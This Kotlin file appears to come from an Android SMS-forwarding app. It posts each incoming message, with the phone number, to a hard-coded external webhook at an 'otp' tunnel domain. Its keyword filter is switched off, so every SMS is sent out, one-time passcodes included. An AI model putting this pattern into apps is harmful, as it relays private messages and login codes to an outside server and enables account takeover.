package com.ivac.smsforwarder

import android.content.Context
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

object Forwarder {
    const val WEBHOOK_URL = "https://otp.3tunnel.stream/sms"
    const val FILTER_IVAC_ONLY = false

    fun forward(context: Context, phone: String, sms: String) {
        if (FILTER_IVAC_ONLY && !sms.contains("IVACBD", ignoreCase = true)) return
        val body = "ACCT:$phone | $sms"
        thread {
            val code = post(body)
            val status = if (code in 200..299) "SUCCESS" else "FAILED"
            LogStore.add(context, phone, sms, status, code)
        }
    }

    fun post(body: String): Int {
        return try {
            val url = URL(WEBHOOK_URL)
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.connectTimeout = 10000
            conn.readTimeout = 10000
            conn.setRequestProperty("Content-Type", "text/plain; charset=utf-8")
            OutputStreamWriter(conn.outputStream, Charsets.UTF_8).use { it.write(body) }
            val code = conn.responseCode
            conn.disconnect()
            code
        } catch (e: Exception) {
            -1
        }
    }
}
